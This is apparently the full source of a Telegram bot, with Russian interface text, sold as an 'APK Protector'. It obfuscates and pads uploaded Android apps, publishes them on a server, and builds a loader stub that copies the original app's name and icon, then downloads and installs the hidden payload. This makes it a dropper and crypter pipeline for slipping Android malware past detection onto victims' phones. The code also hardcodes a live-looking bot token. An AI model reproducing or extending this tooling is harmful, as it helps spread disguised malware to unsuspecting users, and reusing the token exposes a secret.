import asyncio
import html
import logging
import os
import random
import sys
import tempfile
from pathlib import Path

from aiogram import Bot, Dispatcher, F
from aiogram.filters import CommandStart, Command
from aiogram.types import (
    BufferedInputFile, CallbackQuery, Document,
    InlineKeyboardButton, InlineKeyboardMarkup, Message,
)
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger(__name__)

BOT_TOKEN     = "8930660489:AAGTXFi2EX9CKHIKvczpBuXOnsnsicvf_mM"
ALLOWED_USERS = set(
    int(x.strip()) for x in os.environ.get("ALLOWED_USERS", "").split(",") if x.strip()
)

SCRIPT_DIR  = Path(__file__).parent
PROTECT_PY  = SCRIPT_DIR / "protect_apk.py"
DEX_WRAP_PY = SCRIPT_DIR / "dex_wrap.py"
sys.path.insert(0, str(SCRIPT_DIR))
from dex_wrap import extract_apk_info, extract_apk_icon, extract_apk_label
KEYSTORE    = SCRIPT_DIR / "debug.jks"

# По умолчанию — папка рядом с проектом (../server/public).
# Переопределяется через env PUBLIC_DIR или настройки бота.
_DEFAULT_PUBLIC_DIR = str(SCRIPT_DIR.parent / "server" / "public")
_DEFAULT_SERVER_URL = os.environ.get("SERVER_URL", "")

# ── per-user settings ─────────────────────────────────────────────────────────
user_weight:       dict[int, int]  = {}   # user_id -> weight_mb (0 = random)
user_wrap:         dict[int, bool] = {}   # user_id -> build DEX loader (default True)
user_server_url:   dict[int, str]  = {}   # user_id -> SERVER_URL override
user_public_dir:   dict[int, str]  = {}   # user_id -> PUBLIC_DIR override
user_loader_name:  dict[int, str]  = {}   # user_id -> custom loader label ("" = auto)

dp = Dispatcher(storage=MemoryStorage())


class SetWeight(StatesGroup):
    waiting = State()

class SetServerUrl(StatesGroup):
    waiting = State()

class SetPublicDir(StatesGroup):
    waiting = State()

class SetLoaderName(StatesGroup):
    waiting = State()


def allowed(user_id: int) -> bool:
    return not ALLOWED_USERS or user_id in ALLOWED_USERS


# ── keyboards ──────────────────────────────────────────────────────────────────

def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔒 Защитить APK",   callback_data="menu_protect")],
        [InlineKeyboardButton(text="⚙️ Настройки",       callback_data="menu_settings")],
        [InlineKeyboardButton(text="ℹ️ Информация",      callback_data="menu_info")],
    ])


def _fmt_size(nbytes: int) -> str:
    if nbytes >= 1 << 20:
        return f"{nbytes / (1 << 20):.1f} МБ"
    return f"{nbytes / 1024:.0f} КБ"


def _eff_server_url(uid: int) -> str:
    return user_server_url.get(uid) or _DEFAULT_SERVER_URL

def _eff_public_dir(uid: int) -> str:
    return user_public_dir.get(uid) or _DEFAULT_PUBLIC_DIR

def _eff_loader_name(uid: int) -> str:
    return user_loader_name.get(uid, "").strip()

def loader_name_label(uid: int) -> str:
    n = _eff_loader_name(uid)
    return f"📛 Имя лоудера: {n if n else 'авто'}"

def wrap_toggle_label(uid: int) -> str:
    on = user_wrap.get(uid, True)
    return f"🔗 DEX-лоудер: {'✅ вкл' if on else '❌ выкл'}"

def server_url_label(uid: int) -> str:
    url = _eff_server_url(uid)
    short = url[:30] + "…" if len(url) > 30 else (url or "не задан")
    return f"🌐 SERVER_URL: {short}"


def settings_kb(current_mb: int, uid: int = 0) -> InlineKeyboardMarkup:
    def label(v: int) -> str:
        tag = " ✅" if current_mb == v else ""
        return (f"🎲 Авто (до 1 МБ){tag}" if v == 0 else f"📦 {v} МБ{tag}")

    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=label(0),  callback_data="w_0")],
        [
            InlineKeyboardButton(text=label(5),  callback_data="w_5"),
            InlineKeyboardButton(text=label(10), callback_data="w_10"),
            InlineKeyboardButton(text=label(20), callback_data="w_20"),
        ],
        [InlineKeyboardButton(text="✏️ Ввести вручную",    callback_data="w_custom")],
        [InlineKeyboardButton(text=wrap_toggle_label(uid),  callback_data="toggle_wrap")],
        [InlineKeyboardButton(text=loader_name_label(uid),  callback_data="set_loader_name")],
        [InlineKeyboardButton(text=server_url_label(uid),   callback_data="set_server_url")],
        [InlineKeyboardButton(text="📁 Путь public/ (диск)", callback_data="set_public_dir")],
        [InlineKeyboardButton(text="◀️ Назад",              callback_data="menu_back")],
    ])


def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="◀️ Назад", callback_data="menu_back")],
    ])


# ── /start ─────────────────────────────────────────────────────────────────────

WELCOME = (
    "╔══════════════════════════╗\n"
    "║  🛡  <b>APK Protector</b>  🛡  ║\n"
    "╚══════════════════════════╝\n\n"
    "Защищаю Android APK с помощью <b>ProtectAntiLeak</b>:\n"
    "  • рандомизация пакета\n"
    "  • шифрование ресурсов\n"
    "  • padding-вес\n\n"
    "Выбери действие ниже 👇"
)


@dp.message(CommandStart())
async def cmd_start(msg: Message, state: FSMContext) -> None:
    if not allowed(msg.from_user.id):
        return
    await state.clear()
    await msg.answer(WELCOME, parse_mode="HTML", reply_markup=main_menu_kb())


# ── callbacks ──────────────────────────────────────────────────────────────────

@dp.callback_query(F.data == "menu_back")
async def cb_back(cb: CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    await cb.message.edit_text(WELCOME, parse_mode="HTML", reply_markup=main_menu_kb())
    await cb.answer()


@dp.callback_query(F.data == "menu_protect")
async def cb_protect(cb: CallbackQuery) -> None:
    await cb.message.edit_text(
        "📎 <b>Отправь APK-файл</b> в этот чат.\n\n"
        "Бот скачает его, защитит и вернёт обратно.",
        parse_mode="HTML",
        reply_markup=back_kb(),
    )
    await cb.answer()


@dp.callback_query(F.data == "menu_settings")
async def cb_settings(cb: CallbackQuery) -> None:
    uid = cb.from_user.id
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(user_weight.get(uid, 0), uid))
    await cb.answer()


def _settings_text(uid: int) -> str:
    w   = user_weight.get(uid, 0)
    wr  = user_wrap.get(uid, True)
    url = _eff_server_url(uid) or "<не задан>"
    pub = _eff_public_dir(uid)
    ldr = _eff_loader_name(uid) or "авто (из APK)"
    return (
        "⚙️ <b>Настройки</b>\n\n"
        f"Паддинг: <b>{'авто (до 1 МБ)' if w == 0 else f'{w} МБ'}</b>\n"
        f"DEX-лоудер: <b>{'включён' if wr else 'выключен'}</b>\n"
        f"Имя лоудера: <b>{html.escape(ldr)}</b>\n"
        f"SERVER_URL: <code>{html.escape(url)}</code>\n"
        f"public/: <code>{html.escape(pub)}</code>\n\n"
        "Паддинг-вес:"
    )


@dp.callback_query(F.data == "toggle_wrap")
async def cb_toggle_wrap(cb: CallbackQuery) -> None:
    uid = cb.from_user.id
    user_wrap[uid] = not user_wrap.get(uid, True)
    wr = user_wrap[uid]
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(user_weight.get(uid, 0), uid))
    await cb.answer("✅ лоудер вкл" if wr else "❌ лоудер выкл")


@dp.callback_query(F.data == "set_server_url")
async def cb_set_server_url(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetServerUrl.waiting)
    url = _eff_server_url(cb.from_user.id)
    await cb.message.edit_text(
        f"🌐 <b>Введи SERVER_URL</b>\n\n"
        f"Текущий: <code>{html.escape(url or 'не задан')}</code>\n\n"
        "Пример: <code>https://my.server.com</code>",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetServerUrl.waiting)
async def set_server_url_input(msg: Message, state: FSMContext) -> None:
    url = msg.text.strip().rstrip("/")
    if not url.startswith(("http://", "https://")):
        await msg.answer("⚠️ URL должен начинаться с http:// или https://")
        return
    user_server_url[msg.from_user.id] = url
    await state.clear()
    await msg.answer(f"✅ SERVER_URL: <code>{html.escape(url)}</code>",
                     parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "set_public_dir")
async def cb_set_public_dir(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetPublicDir.waiting)
    d = _eff_public_dir(cb.from_user.id)
    await cb.message.edit_text(
        f"📁 <b>Введи путь к public/ на диске</b>\n\n"
        f"Текущий: <code>{html.escape(d)}</code>\n\n"
        "Бот скопирует туда main.apk после защиты.",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetPublicDir.waiting)
async def set_public_dir_input(msg: Message, state: FSMContext) -> None:
    d = msg.text.strip()
    user_public_dir[msg.from_user.id] = d
    await state.clear()
    await msg.answer(f"✅ public/: <code>{html.escape(d)}</code>",
                     parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "set_loader_name")
async def cb_set_loader_name(cb: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(SetLoaderName.waiting)
    cur = _eff_loader_name(cb.from_user.id) or "авто"
    await cb.message.edit_text(
        f"📛 <b>Имя лоудера</b>\n\n"
        f"Текущее: <b>{html.escape(cur)}</b>\n\n"
        "Введи название приложения для лоудера, или отправь «авто» чтобы брать из APK.",
        parse_mode="HTML", reply_markup=back_kb(),
    )
    await cb.answer()


@dp.message(SetLoaderName.waiting)
async def set_loader_name_input(msg: Message, state: FSMContext) -> None:
    name = msg.text.strip()
    uid = msg.from_user.id
    if name.lower() in ("авто", "auto", ""):
        user_loader_name.pop(uid, None)
        await state.clear()
        await msg.answer("✅ Имя лоудера: <b>авто (из APK)</b>",
                         parse_mode="HTML", reply_markup=main_menu_kb())
    else:
        user_loader_name[uid] = name
        await state.clear()
        await msg.answer(f"✅ Имя лоудера: <b>{html.escape(name)}</b>",
                         parse_mode="HTML", reply_markup=main_menu_kb())


@dp.callback_query(F.data == "menu_info")
async def cb_info(cb: CallbackQuery) -> None:
    await cb.message.edit_text(
        "ℹ️ <b>Как это работает</b>\n\n"
        "<b>Шаг 1 — protect_apk.py</b>\n"
        "<code>--keep-package --no-reference --dex-debug</code>\n"
        "Обфусцирует DEX, рандомизирует ресурсы, паддинг.\n\n"
        "<b>Шаг 2 — deploy</b>\n"
        "Защищённый APK кладётся в <code>public/main.apk</code>\n"
        "на сервере (доступен по SERVER_URL/main.apk).\n\n"
        "<b>Шаг 3 — dex_wrap.py</b> (если включён лоудер)\n"
        "Строит stub-APK с рандомным пакетом, который\n"
        "скачивает <code>SERVER_URL/main.apk</code> и устанавливает\n"
        "через PackageInstaller — точно как наш loader.apk.\n\n"
        "Подписывается ключом <code>debug.jks</code>.",
        parse_mode="HTML",
        reply_markup=back_kb(),
    )
    await cb.answer()


@dp.callback_query(F.data.startswith("w_"))
async def cb_weight(cb: CallbackQuery, state: FSMContext) -> None:
    uid = cb.from_user.id
    val = cb.data[2:]
    if val == "custom":
        await state.set_state(SetWeight.waiting)
        await cb.message.edit_text(
            "✏️ Введи вес паддинга в МБ (целое число от 1 до 65):",
            reply_markup=back_kb(),
        )
        await cb.answer()
        return

    user_weight[uid] = int(val)
    w = user_weight[uid]
    await cb.message.edit_text(_settings_text(uid), parse_mode="HTML",
                                reply_markup=settings_kb(w, uid))
    await cb.answer(f"✅ Установлено: {'авто' if w == 0 else f'{w} МБ'}")


@dp.message(SetWeight.waiting)
async def set_weight_input(msg: Message, state: FSMContext) -> None:
    try:
        v = int(msg.text.strip())
        if not 1 <= v <= 65:
            raise ValueError
    except ValueError:
        await msg.answer("⚠️ Введи число от 1 до 65.")
        return
    user_weight[msg.from_user.id] = v
    await state.clear()
    await msg.answer(
        f"✅ Паддинг установлен: <b>{v} МБ</b>",
        parse_mode="HTML",
        reply_markup=main_menu_kb(),
    )


# ── APK processing ─────────────────────────────────────────────────────────────

async def run_protect(input_apk: Path, output_apk: Path, weight_mb: int) -> tuple[bool, str]:
    """Флаги идентичны шагу 4 сервера (защита loader.apk в builder.go)."""
    weight_bytes = (weight_mb << 20) if weight_mb > 0 else random.randint(0, 1 << 20)
    cmd = [
        sys.executable, str(PROTECT_PY),
        "-i", str(input_apk),
        "-o", str(output_apk),
        "--keystore", str(KEYSTORE),
        "--keep-package",
        "--no-reference",
        "--dex-debug",
        "--max-random-weight", str(weight_bytes),
    ]
    if weight_mb > 0:
        cmd += ["--target-random-weight", str(weight_bytes)]
    log.info("protect: %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")


async def run_protect_loader(input_apk: Path, output_apk: Path) -> tuple[bool, str]:
    """Шаг 3: protect_apk на stub-лоудере (loader-стиль: --dex-debug, малый паддинг)."""
    cmd = [
        sys.executable, str(PROTECT_PY),
        "-i", str(input_apk),
        "-o", str(output_apk),
        "--keystore", str(KEYSTORE),
        "--keep-package",
        "--no-reference",
        "--dex-debug",
        "--max-random-weight", str(random.randint(0, 1 << 20)),
    ]
    log.info("protect (loader): %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")


async def run_dex_wrap(output_apk: Path, server_url: str,
                       main_pkg: str = "", main_act: str = "",
                       loader_name: str = "", icon_path: str = "") -> tuple[bool, str]:
    cmd = [
        sys.executable, str(DEX_WRAP_PY),
        "-o", str(output_apk),
        "--server-url", server_url,
        "--keystore", str(KEYSTORE),
    ]
    if main_pkg:
        cmd += ["--main-pkg", main_pkg]
    if main_act:
        cmd += ["--main-act", main_act]
    if loader_name:
        cmd += ["--name", loader_name]
    if icon_path:
        cmd += ["--icon", icon_path]
    log.info("dex_wrap: %s", " ".join(cmd))
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
    )
    out, _ = await proc.communicate()
    return proc.returncode == 0, out.decode(errors="replace")

@dp.message(F.document)
async def handle_doc(msg: Message, bot: Bot, state: FSMContext) -> None:
    if not allowed(msg.from_user.id):
        await msg.answer("❌ Нет доступа.")
        return

    doc: Document = msg.document
    if not doc.file_name or not doc.file_name.lower().endswith(".apk"):
        await msg.answer("⚠️ Нужен файл с расширением <b>.apk</b>", parse_mode="HTML")
        return

    await state.clear()
    uid          = msg.from_user.id
    weight_mb    = user_weight.get(uid, 0)
    do_wrap      = user_wrap.get(uid, True)
    server_url   = _eff_server_url(uid)
    public_dir   = _eff_public_dir(uid)
    weight_label = "авто" if weight_mb == 0 else f"{weight_mb} МБ"

    prog = await msg.answer(
        f"⬇️ <b>Скачиваю</b> <code>{doc.file_name}</code>…\n"
        f"Паддинг: <b>{weight_label}</b>  |  "
        f"DEX-лоудер: <b>{'вкл' if do_wrap else 'выкл'}</b>",
        parse_mode="HTML",
    )

    with tempfile.TemporaryDirectory(prefix="protect_") as tmpdir:
        tmp           = Path(tmpdir)
        input_apk     = tmp / "input.apk"
        protected     = tmp / "protected.apk"      # шаг 1: protect payload → main.apk
        loader_raw    = tmp / "loader_raw.apk"     # шаг 2: dex_wrap stub (скачивает main.apk)
        loader_final  = tmp / "loader_final.apk"   # шаг 3: protect stub (--dex-debug)

        try:
            file_info = await bot.get_file(doc.file_id)
            await bot.download_file(file_info.file_path, destination=str(input_apk))
        except Exception as e:
            await prog.edit_text(f"❌ Ошибка скачивания:\n<code>{e}</code>", parse_mode="HTML")
            return

        # ── Шаг 1: protect_apk на payload (main-стиль) ──────────────────────
        in_mb = input_apk.stat().st_size / (1 << 20)
        steps_label = "[1/2]" if not do_wrap else "[1/3]"
        await prog.edit_text(
            f"🔒 <b>{steps_label} Защищаю payload</b> <code>{doc.file_name}</code> ({in_mb:.1f} МБ)…\n"
            f"Паддинг: <b>{weight_label}</b>",
            parse_mode="HTML",
        )

        ok, protect_log = await run_protect(input_apk, protected, weight_mb)

        if not ok or not protected.exists():
            tail = protect_log[-2000:]
            await prog.edit_text(
                f"❌ <b>Ошибка protect_apk (шаг 1)</b>\n\n<pre>{html.escape(tail)}</pre>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        steps_ok  = ["✅ protect (payload)"]

        # ── Без обёртки: отправляем protected.apk напрямую ──────────────────
        if not do_wrap:
            apk_bytes = protected.read_bytes()
            sz        = _fmt_size(len(apk_bytes))
            out_name  = Path(doc.file_name).stem + "_protected.apk"
            await prog.edit_text(f"📤 <b>Отправляю</b> ({sz})…", parse_mode="HTML")
            await msg.answer_document(
                BufferedInputFile(apk_bytes, filename=out_name),
                caption="\n".join(["✅ <b>Готово!</b>\n",
                                   f"📂 <code>{out_name}</code>",
                                   f"📦 Размер: <b>{sz}</b>",
                                   f"⚖️ Паддинг: <b>{weight_label}</b>",
                                   "\n".join(steps_ok)]),
                parse_mode="HTML",
            )
            await prog.delete()
            return

        # ── Шаг 2: деплоим protected.apk → PUBLIC_DIR/main.apk ──────────────
        if not server_url:
            await prog.edit_text(
                "⚠️ <b>SERVER_URL не задан</b>.\n"
                "Укажи его в настройках (кнопка SERVER URL), затем повтори.",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        await prog.edit_text(
            f"📂 <b>[2/3] Деплою payload</b> на сервер…\n"
            f"<code>{public_dir}/main.apk</code>",
            parse_mode="HTML",
        )
        try:
            pub = Path(public_dir)
            pub.mkdir(parents=True, exist_ok=True)
            import shutil as _shutil
            _shutil.copy2(str(protected), str(pub / "main.apk"))
            steps_ok.append(f"✅ deploy → {public_dir}/main.apk")
        except Exception as e:
            await prog.edit_text(
                f"❌ <b>Ошибка деплоя (шаг 2)</b>\n<code>{html.escape(str(e))}</code>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return

        # ── Шаг 3: dex_wrap — stub-лоудер, скачивает SERVER_URL/main.apk ────
        main_pkg, main_act = extract_apk_info(input_apk)
        # Имя: из настроек → из APK → пусто (dex_wrap выберет рандомное)
        loader_name = _eff_loader_name(uid)
        if not loader_name:
            loader_name = extract_apk_label(input_apk) or ""
        # Иконка: извлекаем из загруженного APK
        icon_out_dir = tmp / "icon"
        icon_file = extract_apk_icon(input_apk, icon_out_dir)
        await prog.edit_text(
            f"📦 <b>[3/3] DEX-лоудер</b>…\n"
            f"Компилирую stub → скачивает <code>{server_url}/main.apk</code>\n"
            f"Пакет: <code>{html.escape(main_pkg or 'неизвестен')}</code>\n"
            f"Имя: <b>{html.escape(loader_name or 'авто')}</b>  "
            f"Иконка: {'✅' if icon_file else '—'}",
            parse_mode="HTML",
        )
        ok2, wrap_log = await run_dex_wrap(loader_raw, server_url,
                                           main_pkg or "", main_act or "",
                                           loader_name,
                                           str(icon_file) if icon_file else "")
        if not ok2 or not loader_raw.exists():
            tail = wrap_log[-1500:]
            await prog.edit_text(
                f"❌ <b>Ошибка dex_wrap (шаг 3)</b>\n\n<pre>{html.escape(tail)}</pre>",
                parse_mode="HTML",
                reply_markup=back_kb(),
            )
            return
        steps_ok.append("✅ dex_wrap (loader stub)")

        # ── Шаг 3б: protect_apk на stub (loader-стиль: --dex-debug) ──────────
        ok3, protect_loader_log = await run_protect_loader(loader_raw, loader_final)
        if ok3 and loader_final.exists():
            final_apk = loader_final
            steps_ok.append("✅ protect (loader, --dex-debug)")
        else:
            tail3 = protect_loader_log[-800:]
            log.warning("protect_loader failed, using raw stub.\n%s", tail3)
            final_apk = loader_raw

        apk_bytes = final_apk.read_bytes()
        sz        = _fmt_size(len(apk_bytes))
        out_name  = Path(doc.file_name).stem + "_loader.apk"

        await prog.edit_text(f"📤 <b>Отправляю лоудер</b> ({sz})…", parse_mode="HTML")

        caption_lines = [
            "✅ <b>Готово!</b>\n",
            f"📂 <code>{out_name}</code>",
            f"📦 Размер: <b>{sz}</b>",
            f"⚖️ Паддинг payload: <b>{weight_label}</b>",
            f"🌐 Сервер: <code>{html.escape(server_url)}</code>",
        ]
        if main_pkg:
            caption_lines.append(f"📱 Пакет: <code>{html.escape(main_pkg)}</code>")
        caption_lines.append("\n".join(steps_ok))

        await msg.answer_document(
            BufferedInputFile(apk_bytes, filename=out_name),
            caption="\n".join(caption_lines),
            parse_mode="HTML",
        )
        await prog.delete()


# ── main ───────────────────────────────────────────────────────────────────────

async def main() -> None:
    bot = Bot(token=BOT_TOKEN)
    log.info("APK Protector bot started.")
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
